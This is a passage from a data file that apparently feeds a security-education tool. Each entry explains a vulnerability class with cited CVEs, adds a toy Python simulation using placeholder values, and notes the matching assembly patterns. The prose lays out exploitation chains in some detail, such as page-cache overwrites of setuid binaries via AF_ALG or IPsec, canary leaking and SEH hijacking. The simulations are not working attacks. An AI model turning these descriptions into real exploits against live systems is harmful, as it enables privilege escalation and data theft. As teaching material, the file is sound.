    def __init__(self, total_ops):
        self.total_ops = total_ops
        self.read_fn = 0
        self.write_fn = 0
        self.close_fn = 3735928559
        self.ioctl_fn = 4196352
        self.init_count = 0

    def partial_init(self, read_addr, write_addr):
        self.read_fn = read_addr
        self.write_fn = write_addr
        self.init_count = 2
        return self.init_count

    def invoke_close(self):
        result = self.close_fn + self.ioctl_fn
        return result

class StackSpray:
    def __init__(self, payload):
        self.payload = payload
        self.spray_count = 0

    def fill(self, count):
        i = 0
        while i < count:
            self.spray_count += 1
            i += 1
        return self.payload * self.spray_count

spray = StackSpray(3735928559)
spray.fill(4)
ops = DriverOps(4)
ops.partial_init(4196352, 4196608)
hijacked = ops.invoke_close()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the stale shellcode address (0xDEADBEEF) into the close_fn stack slot during construction; partial_init\'s movl only writes to read_fn and write_fn slots — invoke_close\'s addl sums the stale close_fn and ioctl_fn values, which in a real driver becomes an indirect call through a garbage function pointer to attacker-sprayed code',
    },
  },
  {
    id: 'timer-callback-uaf',
    name: 'TIMER CALLBACK UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Kernel timer fires after its owning object is freed, executing a callback that dereferences attacker-controlled data in the recycled memory slot.',
    explanation:
      'Timer callback use-after-free (CWE-416 / CWE-672) occurs when a kernel object has an associated timer or ' +
      'delayed-work callback that is not properly cancelled before the object is freed. The timer subsystem holds ' +
      'a reference to the object, but this reference is invisible to the object\'s lifecycle — when the owning code ' +
      'calls kfree(), the timer wheel still holds a stale pointer. Milliseconds later, the timer fires and its ' +
      'callback dereferences the freed slot. If an attacker heap-sprays the freed memory with controlled data before ' +
      'the callback runs, the callback operates on attacker-chosen values — typically corrupting a function pointer ' +
      'or dispatching through an attacker-supplied vtable for arbitrary code execution. The asynchronous, time-delayed ' +
      'nature makes this class uniquely dangerous: the free and use happen in different execution contexts (process vs ' +
      'softirq/workqueue), making the race window wide and deterministic without tight timing requirements. ' +
      'CVE-2021-0920 (Linux AF_UNIX garbage collection, CVSS 6.4) was exploited in the wild on Android devices: ' +
      'a race between close() and the AF_UNIX garbage collector\'s deferred reclaim allowed a UAF on socket inflight ' +
      'file descriptors — the freed socket structure was reclaimed by a heap spray, and the garbage collector\'s ' +
      'callback operated on attacker-controlled data for kernel code execution. Google TAG confirmed active exploitation ' +
      'targeting Android as an in-the-wild zero-day. CVE-2024-1085 (netfilter nf_tables, CVSS 7.8) triggered when the ' +
      'nft_setelem_catchall_deactivate() function freed a catch-all set element that was still referenced by the next ' +
      'generation — the deferred cleanup callback fired on the freed element, enabling unprivileged local privilege ' +
      'escalation to root on kernels 5.13 through 6.7. CVE-2022-0995 (Linux watch_queue, CVSS 7.8) exposed the ' +
      'same pattern: a notification filter\'s cleanup work raced with pipe destruction, yielding kernel code ' +
      'execution from unprivileged user namespaces. ' +
      'In the assembly, movl stores the handler and data into TimerObj stack slots; destroy\'s movl zeroes them ' +
      '(simulating kfree); the sprayer\'s movl writes 0xDEADBEEF into those same offsets before the timer fires — ' +
      'fire_callback\'s addl sums the attacker-controlled handler and data, which in a real kernel becomes an indirect ' +
      'call through a corrupted function pointer to attacker-sprayed code.',
    code:
`# CVE pattern: timer fires after kfree — callback hits attacker-sprayed slot
class TimerObj:
    def __init__(self, handler, interval):
        self.handler = handler
        self.interval = interval
        self.data = 0
        self.freed = 0

    def arm(self, callback_data):
        self.data = callback_data
        return self.data

    def destroy(self):
        self.handler = 0
        self.data = 0
        self.freed = 1
        return self.freed

class TimerWheel:
    def __init__(self, capacity):
        self.capacity = capacity
        self.pending = 0
        self.fired = 0

    def schedule(self, obj):
        self.pending += 1
        return self.pending

    def fire_callback(self, obj):
        result = obj.handler + obj.data
        self.fired += 1
        return result

class HeapSprayer:
    def __init__(self, payload):
        self.payload = payload
        self.count = 0

    def spray(self, target, rounds):
        i = 0
        while i < rounds:
            self.count += 1
            i += 1
        target.handler = self.payload
        target.data = self.payload
        return self.count

timer_obj = TimerObj(4196352, 100)
timer_obj.arm(256)
wheel = TimerWheel(64)
wheel.schedule(timer_obj)
timer_obj.destroy()
sprayer = HeapSprayer(3735928559)
sprayer.spray(timer_obj, 4)
hijacked = wheel.fire_callback(timer_obj)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the original handler and data into TimerObj stack slots; destroy\'s movl zeroes them (simulating kfree) but the timer wheel retains a stale reference — the sprayer\'s movl overwrites the freed slots with 0xDEADBEEF before fire_callback\'s addl sums the attacker-controlled values, which in a real kernel becomes an indirect call through a corrupted function pointer in the recycled memory slot',
    },
  },
  {
    id: 'zenbleed-regfile',
    name: 'ZENBLEED REGISTER LEAK',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Speculative vzeroupper rollback fails to restore register state, leaking cross-process data from the shared CPU register file.',
    explanation:
      'Zenbleed (CVE-2023-20593 / CWE-1303) exploits a microarchitectural bug in AMD Zen 2 processors: the ' +
      'vzeroupper instruction zeroes the upper 128 bits of YMM registers to optimize AVX-to-SSE transitions. ' +
      'When vzeroupper is speculatively executed but the branch mispredicts and rolls back, the Zen 2 register ' +
      'rename logic fails to properly restore the register\'s prior state — the physical register entry is left ' +
      'in an undefined state containing data from a different process, thread, or virtual machine that previously ' +
      'used the same physical register. Crucially, this is not a timing attack or side-channel: the stale register ' +
      'contents can be read directly by unprivileged code at up to 30 KB per core per second — fast enough to ' +
      'capture AES keys, passwords, authentication cookies, and session tokens from any workload sharing the ' +
      'same physical core. Discovered by Tavis Ormandy of Google Project Zero in July 2023, Zenbleed affects ' +
      'all AMD Zen 2 CPUs: Ryzen 3000/4000 desktop and laptop processors, Threadripper PRO 3000, and EPYC ' +
      '"Rome" server chips deployed across AWS, Azure, and GCP. Unlike Spectre, no victim cooperation, shared ' +
      'address space, or cache probing is needed — the attacker simply polls the register file from an ' +
      'unprivileged process. The specific trigger sequence is vcvtsi2ss/vmovupd/vzeroupper, where overlapping ' +
      'XMM and YMM register dependencies cause the rollback to leave the YMM register in an undefined state. ' +
      'AMD issued microcode fix AGESA ComboAM4v2PI 1.2.0.Ca (chicken bit DE_CFG[9]) with no measurable ' +
      'performance impact, but unpatched systems remain fully exposed. ' +
      'In the assembly, movl stores the victim\'s AES key and session token into stack slots representing the ' +
      'register file; spec_vzeroupper\'s movl zeroes them but rollback\'s movl restores the stale values — ' +
      'the attacker\'s addl in sample_register sums the leaked register contents without any cache timing or ' +
      'shared memory, directly observing cross-process secrets from the physical register file.',
    code:
`# CVE pattern: vzeroupper rollback leaks stale register data cross-process
class RegisterFile:
    def __init__(self, capacity):
        self.capacity = capacity
        self.ymm0_lo = 0
        self.ymm0_hi = 0
        self.ymm1_lo = 0
        self.ymm1_hi = 0
        self.rename_valid = 1

    def load_victim_data(self, key, token):
        self.ymm0_hi = key
        self.ymm1_hi = token
        return self.ymm0_hi + self.ymm1_hi

    def spec_vzeroupper(self):
        self.ymm0_hi = 0
        self.ymm1_hi = 0
        self.rename_valid = 0
        return self.rename_valid

    def rollback(self, stale_key, stale_token):
        if self.rename_valid == 0:
            self.ymm0_hi = stale_key
            self.ymm1_hi = stale_token
            self.rename_valid = 1
        return self.rename_valid

class Attacker:
    def __init__(self, core_id):
        self.core_id = core_id
        self.leaked = 0
        self.samples = 0

    def sample_register(self, regfile):
        self.leaked = regfile.ymm0_hi + regfile.ymm1_hi
        self.samples += 1
        return self.leaked

regfile = RegisterFile(16)
aes_key = 3405691582
session_tok = 3735928559
regfile.load_victim_data(aes_key, session_tok)
regfile.spec_vzeroupper()
regfile.rollback(aes_key, session_tok)
attacker = Attacker(0)
leaked = attacker.sample_register(regfile)
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the victim\'s AES key (0xCAFEBABE) and session token (0xDEADBEEF) into register-file stack slots; spec_vzeroupper\'s movl zeroes them but rollback\'s movl restores the stale values — the attacker\'s addl in sample_register sums the leaked register contents without any cache timing or shared memory, directly observing cross-process secrets from the physical register file',
    },
  },
  {
    id: 'use-before-init',
    name: 'USE-BEFORE-INITIALIZATION',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Conditional branch skips variable initialization; attacker stack-sprays the prior frame so the uninitialized variable inherits a controlled value used as a function pointer.',
    explanation:
      'Use-before-initialization (CWE-457) occurs when a variable is declared but a conditional code path ' +
      'skips its assignment, leaving it with whatever garbage value occupies that stack slot from a prior call ' +
      'frame. Unlike uninitialized buffer reads (CWE-908), which leak stale data passively, use-before-init ' +
      'lets the attacker CONTROL the uninitialized value via targeted stack spraying: a prior syscall ' +
      'deliberately places a payload (e.g. a shellcode address) at the exact stack offset the vulnerable ' +
      'function\'s local variable will occupy. When the branch skips initialization, the variable inherits the ' +
      'sprayed value — if it\'s used as a function pointer, array index, or allocation size, the attacker gains ' +
      'code execution or arbitrary memory access. ' +
      'CVE-2025-20766 (MediaTek display subsystem, CVSS 7.8) exploited an uninitialized variable in the display ' +
      'driver to achieve local privilege escalation across 30+ chipset models without user interaction. ' +
      'CVE-2025-29952 (AMD SEV firmware) exploited CWE-457 to corrupt Reverse Map Table memory, compromising ' +
      'guest VM integrity from a privileged host context. Research presented at NDSS 2017 ("Unleashing ' +
      'Use-Before-Initialization Vulnerabilities in the Linux Kernel Using Targeted Stack Spraying") demonstrated ' +
      'that deterministic stack spraying — combining symbolic execution with guided fuzzing to identify kernel ' +
      'inputs that leave attacker-controlled data at specific stack offsets — could weaponize eight kernel ' +
      'uninitialized-variable CVEs, converting low-CVSS information leaks into reliable privilege escalation. ' +
      'In the assembly, movl loads the spray payload (0xDEADBEEF) from the StackRegion into the fn_ptr slot; ' +
      'cmpl checks cmd against 42 but when cmd==0 the conditional branch skips the safe movl that would ' +
      'overwrite fn_ptr with a legitimate address — addl then uses the stale spray value directly as a ' +
      'function pointer offset, giving the attacker deterministic code execution.',
    code:
`# CVE pattern: branch skips init — stack-sprayed value used as fn_ptr
class StackRegion:
    def __init__(self, size):
        self.size = size
        self.frame0 = 0
        self.frame1 = 0
        self.frame2 = 0
        self.sprayed = 0

    def spray_via_syscall(self, payload, rounds):
        self.frame0 = payload
        self.frame1 = payload
        self.frame2 = payload
        i = 0
        while i < rounds:
            self.sprayed += 1
            i += 1
        return self.sprayed

class VulnIoctl:
    def __init__(self, stack):
        self.fn_ptr = stack.frame0
        self.initialized = 0
        self.result = 0

    def handle(self, cmd, arg):
        if cmd == 42:
            self.fn_ptr = 4196352
            self.initialized = 1
        self.result = self.fn_ptr + arg
        return self.result

region = StackRegion(8192)
region.spray_via_syscall(3735928559, 4)
handler = VulnIoctl(region)
hijacked = handler.handle(0, 256)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl loads the spray payload (0xDEADBEEF) from the prior frame into the fn_ptr stack slot during VulnIoctl construction; cmpl checks cmd against 42 but the conditional branch skips the safe movl that would overwrite fn_ptr with a legitimate address — addl then uses the stale attacker-sprayed value as a function pointer offset, giving the attacker code execution via deterministic stack spraying',
    },
  },
  {
    id: 'auth-bypass',
    name: 'AUTHORIZATION BYPASS',
    severity: 'CRITICAL',
    category: 'Access Control',
    description: 'Missing role check after authentication lets any logged-in user reach admin endpoints, creating unauthorized accounts or exfiltrating sensitive data.',
    explanation:
      'Authorization bypass (CWE-862 / CWE-863) occurs when an application verifies that a user is authenticated ' +
      '(valid session token) but fails to verify that the authenticated user is authorized (correct role or permission) ' +
      'for the requested action. The attacker authenticates as a low-privileged user, then directly accesses admin-only ' +
      'endpoints — creating administrator accounts, modifying configurations, or exfiltrating sensitive data. ' +
      'CWE-862 (Missing Authorization) ranks in the 2025 CWE Top 25 Most Dangerous Software Weaknesses and ' +
      'Broken Access Control holds the #1 position in the OWASP Top 10. ' +
      'CVE-2023-22515 (Atlassian Confluence, CVSS 10.0) allowed unauthenticated remote attackers to create unauthorized ' +
      'administrator accounts by accessing the server setup endpoint directly — exploited as a zero-day by nation-state ' +
      'actors before the patch and added to CISA\'s Known Exploited Vulnerabilities catalog. CVE-2024-0204 (Fortra ' +
      'GoAnywhere MFT, CVSS 9.8) let any user create an admin account via the administration portal by navigating to ' +
      'the initial setup wizard path, bypassing all role checks entirely. CVE-2024-57726 (SimpleHelp, CISA KEV 2026) ' +
      'allowed low-privileged technicians to create API keys with server-admin permissions, escalating from a ' +
      'constrained support role to full platform control. ' +
      'In the assembly, cmpl checks only token validity (session.valid == 1) but no subsequent cmpl verifies ' +
      'role_level >= required_role — the branch jumps directly to the movl that returns sensitive data, skipping ' +
      'the authorization gate entirely. The absence of a second comparison instruction is the vulnerability itself.',
    code:
`# CVE pattern: authn without authz — low-priv user reaches admin endpoint
class Session:
    def __init__(self, user_id, role_level):
        self.user_id = user_id
        self.role_level = role_level
        self.token = user_id * 1337
        self.valid = 1

class AdminPanel:
    def __init__(self, required_role):
        self.required_role = required_role
        self.secret_config = 3405691582
        self.user_records = 3735928559
        self.accessed_by = 0

    def check_auth(self, session):
        if session.valid == 1:
            self.accessed_by = session.user_id
        return self.accessed_by

    def get_records(self, record_id):
        if record_id == 0:
            result = self.secret_config
        elif record_id == 1:
            result = self.user_records
        else:
            result = 0
        return result

panel = AdminPanel(100)
attacker = Session(42, 1)
panel.check_auth(attacker)
stolen = panel.get_records(0)
total = stolen + attacker.role_level
print(total)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl checks session.valid == 1 (authentication) but no subsequent cmpl verifies role_level >= required_role (authorization) — the branch jumps directly past the missing authz gate; movl returns secret_config (0xCAFEBABE) to the attacker\'s low-privilege session, granting full admin data access without role verification',
    },
  },
  {
    id: 'supply-chain-backdoor',
    name: 'SUPPLY CHAIN BACKDOOR',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'A trojanized library function contains a hidden trigger that redirects control flow to execute attacker-controlled payloads when a magic value is detected in input.',
    explanation:
      'Supply chain backdoors (CWE-506 Embedded Malicious Code) are inserted into trusted libraries by compromised maintainers ' +
      'or build systems, lying dormant until a specific trigger activates the payload. The canonical example is CVE-2024-3094 ' +
      '(XZ Utils, CVSS 10.0): a multi-year social engineering campaign planted IFUNC resolvers in liblzma that hooked ' +
      'OpenSSH\'s RSA_public_decrypt at library load time. When sshd called the hooked function, the backdoor checked the RSA ' +
      'modulus for an Ed448 signature matching the attacker\'s private key — if valid, it executed the decrypted payload via ' +
      'system() before authentication completed, granting full remote code execution to anyone holding the key. Build-system ' +
      'guards ensured the payload only activated on x86-64 glibc systems using dpkg or rpm, evading detection on other platforms. ' +
      'Similarly, CVE-2021-44228 (Log4Shell, CVSS 10.0) turned a ubiquitous logging library into an RCE vector via JNDI lookup ' +
      'strings embedded in user input. The supply chain attack surface extends to package registries (event-stream/CVE-2018-16492, ' +
      'ua-parser-js/CVE-2022-25927) and build pipelines (SolarWinds/CVE-2020-14005). ' +
      'In the assembly, a cmpl against a magic constant (the trigger value) gates a conditional jump: if the comparison matches, ' +
      'execution branches to movl instructions that load the hidden payload address into a register and call it — otherwise the ' +
      'benign path continues normally, making the backdoor invisible during ordinary operation.',
    code:
`# CVE pattern: library IFUNC hook with magic-value trigger (XZ/CVE-2024-3094 style)
class CryptoLib:
    def __init__(self, version):
        self.version = version
        self.hook_installed = 0
        self.calls_processed = 0
        self.payload_addr = 3735929054
        self.magic_trigger = 3405691582

    def install_hook(self, target_func):
        if self.version == 56001:
            self.hook_installed = 1
        return self.hook_installed

    def decrypt(self, modulus, key_id):
        self.calls_processed += 1
        result = 0
        if self.hook_installed == 1:
            if modulus == self.magic_trigger:
                result = self.payload_addr
            else:
                result = modulus * 2
        else:
            result = modulus * 2
        return result

class Server:
    def __init__(self, lib):
        self.lib = lib
        self.auth_count = 0

    def handle_connection(self, client_key):
        decrypted = self.lib.decrypt(client_key, 0)
        if decrypted == self.lib.payload_addr:
            self.auth_count += 99
        else:
            self.auth_count += 1
        return self.auth_count

lib = CryptoLib(56001)
lib.install_hook(0)
srv = Server(lib)
normal = srv.handle_connection(12345)
backdoor = srv.handle_connection(3405691582)
total = normal + backdoor
print(total)
`,
    badAsm: {
      patterns: ['cmpl', 'je', 'movl'],
      description: 'cmpl compares the modulus argument against the magic trigger constant (0xCAFEBABE); je branches to the backdoor path only when the attacker\'s crafted input matches — movl then loads the payload address (0xDEAD_C0DE) into the return register, redirecting execution to attacker-controlled code while all other inputs follow the benign decryption path undetected',
    },
  },
  {
    id: 'copy-fail',
    name: 'COPY FAIL',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'A logic flaw in the kernel crypto subsystem lets an unprivileged user write 4 controlled bytes into any readable file\'s page cache, corrupting setuid binaries to gain root.',
    explanation:
      'Copy Fail (CVE-2026-31431, CVSS 7.8) is a deterministic logic flaw in the Linux kernel\'s algif_aead ' +
      'module — the AF_ALG interface exposing AEAD cryptographic operations to userspace. A 2017 optimization ' +
      'made decrypt operations in-place: the code copies AAD and ciphertext into the RX scatterlist but chains ' +
      'authentication-tag pages by reference via sg_chain(), then sets req->src = req->dst. When an attacker ' +
      'splices page-cache-backed pages from a readable file (e.g. /usr/bin/su) into the TX socket, those file ' +
      'pages end up in the writable destination scatterlist. The authencesn(hmac(sha256),cbc(aes)) template ' +
      'writes four bytes of Extended Sequence Number scratch data at offset assoclen + cryptlen — which now ' +
      'lands inside the spliced file\'s cached page, bypassing all permission checks. No race window, no KASLR ' +
      'bypass, no kernel address leak needed: a 732-byte script triggers a controlled 4-byte overwrite ' +
      'deterministically. The attacker targets a setuid binary\'s authentication logic, patching it in-memory so ' +
      'it grants a root shell. Because only the page cache is modified, on-disk file-integrity monitors detect ' +
      'nothing. The upstream fix (commit a664bf3d603d, April 2026) reverts the in-place optimization entirely. ' +
      'In the assembly, the movl that writes the ESN scratch value at the computed dst offset is the corruption ' +
      'primitive — addl calculates assoclen + cryptlen, and the subsequent store overwrites memory the kernel ' +
      'still maps to the victim file\'s page cache.',
    code:
`# CVE pattern: AF_ALG in-place AEAD overwrites page cache (Copy Fail / CVE-2026-31431)
class AlgifAead:
    def __init__(self, key_size):
        self.key_size = key_size
        self.assoclen = 0
        self.cryptlen = 0
        self.inplace = 0
        self.esn_offset = 0

    def setup(self, assoclen, cryptlen):
        self.assoclen = assoclen
        self.cryptlen = cryptlen
        self.esn_offset = assoclen + cryptlen
        self.inplace = 1
        return self.esn_offset

    def decrypt_inplace(self, src_val):
        result = src_val
        if self.inplace == 1:
            result = src_val + self.esn_offset
        return result

class PageCache:
    def __init__(self, file_inode):
        self.file_inode = file_inode
        self.page_data = 0
        self.is_dirty = 0
        self.refcount = 1

    def splice_to_socket(self, dst_offset):
        self.refcount += 1
        return self.refcount

    def overwrite(self, offset, esn_scratch):
        self.page_data = esn_scratch
        self.is_dirty = 1
        return self.is_dirty

sock = AlgifAead(256)
esn_off = sock.setup(16, 48)
cache = PageCache(100663)
refs = cache.splice_to_socket(esn_off)
decrypted = sock.decrypt_inplace(64)
if sock.inplace == 1:
    corrupted = cache.overwrite(esn_off, 3735929054)
after = cache.page_data
print(after)
`,
    badAsm: {
      patterns: ['movl', 'addl', 'cmpl'],
      description: 'addl computes the ESN scratch offset (assoclen + cryptlen); movl writes the 4-byte scratch value at that offset in the destination scatterlist — because sg_chain() linked the page-cache page by reference, this store lands inside the cached setuid binary; cmpl against the inplace flag gates the vulnerable in-place decryption path',
    },
  },
  {
    id: 'canary-leak',
    name: 'STACK CANARY LEAK',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Out-of-bounds read or format specifier leaks the stack canary, letting the attacker craft overflow payloads that pass __stack_chk_fail verification.',
    explanation:
      'Stack canaries (SSP / __stack_chk_guard / CWE-200 adjacent) are random sentinel values placed between ' +
      'local buffers and saved registers on each stack frame. Before returning, the function epilogue compares ' +
      'the canary against the original value loaded from %fs:0x28 (thread-local storage on x86-64) — if they ' +
      'differ, __stack_chk_fail aborts the process, blocking naive stack smashing. However, a separate ' +
      'information-disclosure primitive — a format string %p leak, an out-of-bounds read, or a partial ' +
      'overwrite that leaves the canary intact — can reveal the sentinel to the attacker. With the canary ' +
      'known, the overflow payload includes the correct value at the exact stack offset, and the epilogue\'s ' +
      'comparison passes silently, allowing the overwritten return address to redirect execution. ' +
      'In fork-and-accept servers (Apache prefork, OpenSSH), child processes inherit the parent\'s canary, ' +
      'enabling byte-by-byte brute force — only 256 × 8 = 2048 attempts to recover the full 64-bit value. ' +
      'CVE-2023-6246 (glibc __vsyslog_internal heap overflow, CVSS 8.4) required canary bypass for its ' +
      'local privilege escalation chain on Debian 12, Ubuntu 23.04/23.10, and Fedora 37–38. CVE-2025-32756 ' +
      '(Fortinet stack overflow, CVSS 9.8) was actively exploited in the wild where canary values were ' +
      'recoverable via adjacent format-string disclosure. A 2018 EURECOM study ("Smashing the Stack ' +
      'Protector for Fun and Profit") demonstrated a generic attack vector bypassing canaries on multi-threaded ' +
      'Linux software by overwriting the TLS-stored master canary from an adjacent thread\'s stack overflow. ' +
      'GCC\'s -fstack-protector-strong only instruments functions containing character arrays or address-taken ' +
      'locals, leaving many functions entirely unprotected. ' +
      'In the assembly, `movl` loads the canary from the guard slot during leak_past_buf; the overflow\'s ' +
      '`movl` writes the leaked value back at the same stack offset; `cmpl` in check_canary compares them — ' +
      'the match lets `ret` execute with the attacker\'s overwritten return address, redirecting control ' +
      'flow to libc system() despite stack protection being enabled.',
    code:
`# CVE pattern: OOB read leaks canary — crafted overflow passes __stack_chk
class ProtectedFrame:
    def __init__(self, buf_val, guard):
        self.buf = buf_val
        self.canary = guard
        self.saved_rbp = 4196352
        self.ret_addr = 4196608
        self.check_ok = 0

    def leak_past_buf(self, index):
        if index == 0:
            result = self.buf
        elif index == 1:
            result = self.canary
        elif index == 2:
            result = self.saved_rbp
        else:
            result = self.ret_addr
        return result

    def overflow(self, data, canary_val, ret):
        self.buf = data
        self.canary = canary_val
        self.saved_rbp = 1094795585
        self.ret_addr = ret
        return self.ret_addr

    def check_canary(self, original):
        if self.canary == original:
            self.check_ok = 1
        return self.check_ok

frame = ProtectedFrame(256, 305419896)
stolen = frame.leak_past_buf(1)
frame.overflow(3735928559, stolen, 4151632)
passed = frame.check_canary(305419896)
hijacked = frame.ret_addr + passed
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'movl in leak_past_buf reads the canary value (0x12345678) from the guard stack slot; the overflow\'s movl writes the leaked value back at the same offset; cmpl in check_canary compares them and the match lets execution continue — the attacker\'s ret_addr (libc system) is loaded by the final movl, hijacking control flow despite -fstack-protector-strong',
    },
  },
  {
    id: 'seh-overwrite',
    name: 'EXCEPTION HANDLER HIJACK',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Buffer overflow overwrites stack-resident exception handler records, redirecting exception dispatch to attacker code while bypassing stack canaries entirely.',
    explanation:
      'Structured Exception Handler overwrite (CWE-121 / CWE-460) exploits the stack-resident exception handler ' +
      'chain that Windows (SEH) and C++ runtimes maintain for stack unwinding. Each stack frame registers an exception ' +
      'record — a {next, handler} pair — linked into a singly-linked list anchored at the Thread Information Block ' +
      '(FS:[0] on x86, GS:[0] on x86-64). When an exception fires (access violation, divide-by-zero, or any hardware ' +
      'fault), the dispatcher walks the chain and calls each handler until one handles the exception. A buffer overflow ' +
      'that reaches the SEH records overwrites the handler pointer with a shellcode or gadget address; the attacker then ' +
      'triggers an exception — often the overflow itself touching an unmapped page — and the dispatcher jumps to ' +
      'attacker-controlled code. The critical insight: stack canaries (__stack_chk_guard) are verified only in the ' +
      'function epilogue (before ret), but SEH dispatch occurs during execution when the exception fires — before ' +
      'the canary check ever runs — so the entire stack protection mechanism is bypassed. ' +
      'CVE-2017-11882 (Microsoft Equation Editor, CVSS 7.8) is the defining example: a 40-byte stack buffer overflow ' +
      'in EQNEDT32.EXE allowed overwriting the SEH chain and return address — with no ASLR, DEP, or SafeSEH compiled ' +
      'into the binary, exploitation was trivial via malicious Office documents. Lazarus Group, APT28, and dozens of ' +
      'cybercrime operations weaponized this CVE for years after disclosure, making it one of the most exploited Office ' +
      'vulnerabilities in history. CVE-2009-1535 (IIS 6.0 WebDAV) was the classic network-facing SEH overwrite enabling ' +
      'remote code execution on web servers. On Linux, GCC-generated .eh_frame DWARF unwind tables contain personality ' +
      'routine function pointers serving the same role; corruption of these tables redirects C++ exception unwinding to ' +
      'attacker-chosen addresses. Microsoft introduced SafeSEH (validating handlers against a compile-time whitelist) ' +
      'and SEHOP (verifying chain integrity via a sentinel record at the tail), but binaries compiled without /SAFESEH ' +
      'or legacy 32-bit software remain fully vulnerable. ' +
      'In the assembly, movl stores the legitimate handler address into the SEH record stack slot during construction; ' +
      'the overflow loop\'s addl spills past buf_cap — movl then overwrites the handler slot with 0xDEADBEEF; ' +
      'dispatch_exception\'s addl combines the hijacked handler with the chain pointer for execution; cmpl in ' +
      'canary_check verifies the canary AFTER the exception has already dispatched, demonstrating why SEH overwrite ' +
      'bypasses stack protection entirely.',
    code:
`# CVE pattern: overflow corrupts SEH record — exception dispatch bypasses canary
class SEHRecord:
    def __init__(self, handler, next_ptr):
        self.handler = handler
        self.next_ptr = next_ptr
        self.dispatched = 0

    def dispatch_exception(self):
        result = self.handler + self.next_ptr
        self.dispatched = 1
        return result

class StackFrame:
    def __init__(self, buf_cap, canary):
        self.buf_cap = buf_cap
        self.buf_data = 0
        self.canary = canary
        self.spill = 0

    def overflow(self, value, count):
        i = 0
        while i < count:
            self.buf_data += value
            if i >= self.buf_cap:
                self.spill += 1
            i += 1
        return self.spill

    def canary_check(self, original):
        if self.canary == original:
            return 1
        return 0

seh = SEHRecord(4196352, 4196608)
frame = StackFrame(8, 305419896)
frame.overflow(16, 12)
seh.handler = 3735928559
hijacked = seh.dispatch_exception()
passed = frame.canary_check(305419896)
result = hijacked + passed
print(result)
`,
    badAsm: {
      patterns: ['movl', 'addl', 'cmpl'],
      description: 'movl stores the legitimate handler address (0x400800) into the SEH record stack slot during construction; the overflow loop\'s addl spills past buf_cap — movl overwrites the handler slot with 0xDEADBEEF; dispatch_exception\'s addl combines the hijacked handler with the chain pointer; cmpl in canary_check verifies the canary AFTER the exception has already dispatched, demonstrating why SEH overwrite bypasses stack protection entirely',
    },
  },
  {
    id: 'dirty-clone',
    name: 'DIRTYCLONE SKB FLAG LOSS',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Packet cloning drops the SKBFL_SHARED_FRAG safety flag, letting IPsec decrypt in-place into the page cache and silently overwrite setuid binaries for root.',
    explanation:
      'DirtyClone (CVE-2026-43503 / CWE-416, CVSS 8.8) exploits a flag-propagation flaw in the Linux kernel\'s ' +
      'skbuff networking stack. The kernel tags any sk_buff holding page-cache-backed fragment references with the ' +
      'SKBFL_SHARED_FRAG flag — skb_has_shared_frag() reads this tag to decide whether a payload can be mutated ' +
      'in place. The bug: __pskb_copy_fclone() silently drops the flag when cloning a packet. A netfilter TEE rule ' +
      '(which duplicates packets internally via __pskb_copy_fclone) creates a cloned skb that references a ' +
      'page-cache page from /usr/bin/su but reports nothing is shared. The cloned skb reaches esp_input() where ' +
      'IPsec decrypts the payload directly into the buffer — which still maps the page cache page. By manipulating ' +
      'the AES-CBC key, IV, and packet layout, the attacker computes ciphertext that decrypts into specific bytes, ' +
      'patching the authentication logic of su in memory. The next execution of su uses the modified cached page ' +
      'and grants root without a password. Because page cache is shared at the host level but capabilities are ' +
      'namespaced, an unprivileged user with user-namespace access (default on Debian and Fedora) can trigger the ' +
      'clone path. Discovered by JFrog Security Research and disclosed June 2026, the fix was merged as commit ' +
      '48f6a5356a33 in Linux v7.1-rc5 (May 24, 2026). File integrity tools that hash on-disk files report no change ' +
      'because DirtyClone corrupts only the in-memory page cache, never touching disk. ' +
      'In the assembly, movl sets the shared_frag flag to 1 on the original skb; clone_packet\'s movl copies the ' +
      'payload but does NOT copy the flag — cmpl in decrypt_inplace checks shared_frag == 0 on the clone and the ' +
      'branch allows movl to overwrite page_data with the decrypted payload (0xDEADBEEF), silently corrupting the ' +
      'page cache of the setuid binary.',
    code:
`# CVE pattern: skb clone drops SHARED_FRAG — IPsec writes page cache
class SkBuff:
    def __init__(self, data, frag_page):
        self.data = data
        self.frag_page = frag_page
        self.shared_frag = 1
        self.cloned = 0

    def clone_packet(self):
        clone = SkBuff(self.data, self.frag_page)
        clone.shared_frag = 0
        clone.cloned = 1
        return clone

class PageCache:
    def __init__(self, inode, data):
        self.inode = inode
        self.data = data
        self.dirty = 0

    def read(self):
        result = self.data + self.inode
        return result

class EspDecryptor:
    def __init__(self, key):
        self.key = key
        self.decrypted = 0

    def decrypt_inplace(self, skb, cache, payload):
        if skb.shared_frag == 0:
            cache.data = payload
            self.decrypted = 1
        return self.decrypted

su_page = PageCache(4196352, 1094795585)
original = SkBuff(256, su_page.data)
clone = original.clone_packet()
esp = EspDecryptor(305419896)
esp.decrypt_inplace(clone, su_page, 3735928559)
hijacked = su_page.read()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl sets shared_frag=1 on the original skb, but clone_packet\'s movl copies the payload without the flag — cmpl in decrypt_inplace checks shared_frag == 0 on the clone and the branch allows movl to overwrite page_data with the decrypted payload (0xDEADBEEF), silently corrupting the page cache of /usr/bin/su without touching disk',
    },
  },
  {
    id: 'downfall-gds',
    name: 'DOWNFALL GATHER LEAK',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Intel gather instruction transiently forwards stale vector register data from co-resident threads, leaking AES keys and secrets via cache side-channel.',
    explanation:
      'Downfall / Gather Data Sampling (CVE-2022-40982 / CWE-203, CVSS 6.5 but critical practical impact) ' +
